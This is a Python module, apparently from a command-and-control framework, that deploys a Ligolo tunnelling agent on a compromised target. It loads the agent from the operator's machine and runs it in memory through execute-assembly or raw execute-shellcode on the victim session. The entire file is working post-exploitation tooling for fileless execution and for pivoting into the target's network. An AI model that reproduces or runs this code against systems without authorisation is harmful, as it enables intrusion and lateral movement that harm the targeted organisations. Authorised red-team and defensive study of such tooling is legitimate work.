"""
Callback operations: Ligolo agent deployment.

Supports two execution methods:
- execute-assembly: .NET assembly executed in-memory via execute_assembly
- execute-shellcode: Raw shellcode executed in-memory via execute_shellcode
"""

from pathlib import Path

from .base import BaseOperation


async def deploy_ligolo(op_id: str, session_id: str, params: dict):
    """Upload and execute a Ligolo agent on the target.

    Parameters (from action template):
        exec_method: "execute-assembly" or "execute-shellcode"
        filepath: Path to the Ligolo agent file on the operator machine
        insecure: If truthy, adds --insecure to the agent arguments
    """
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    exec_method = params.get("exec_method", "execute-assembly")
    filepath = params.get("filepath", "").strip()
    insecure = params.get("insecure", "")

    if not filepath:
        op.log("No agent filepath specified", level="error")
        return

    agent_path = Path(filepath)
    if not agent_path.exists():
        op.log(f"Agent file not found: {agent_path}", level="error")
        return

    # Build arguments string
    args_parts = []
    if insecure and insecure not in ("false", "0", "off"):
        args_parts.append("--insecure")
    arguments = " ".join(args_parts)

    agent_data = agent_path.read_bytes()
    op.log(f"Loaded agent ({len(agent_data)} bytes) from {agent_path.name}")

    if exec_method == "execute-assembly":
        op.log(f"[*] execute-assembly -- {agent_path.name} {arguments}".rstrip())
        try:
            result = await session.execute_assembly(
                assembly=agent_data,
                arguments=arguments,
                process="",
                is_dll=False,
                arch="x64",
                class_name="",
                method="",
                app_domain="",
            )
            stdout = result.Output.decode("utf-8", errors="replace") if result.Output else ""
            if stdout:
                op.log(f"Assembly output: {stdout[:500]}")
            op.log("Ligolo agent launched via execute-assembly")
        except Exception as e:
            op.log(f"execute-assembly failed: {e}", level="error")

    elif exec_method == "execute-shellcode":
        op.log(f"[*] execute-shellcode -- {agent_path.name}")
        try:
            await session.execute_shellcode(
                data=agent_data,
                rwx=False,
                pid=0,
            )
            op.log("Ligolo agent launched via execute-shellcode")
        except Exception as e:
            op.log(f"execute-shellcode failed: {e}", level="error")

    else:
        op.log(f"Unknown execution method: {exec_method}", level="error")
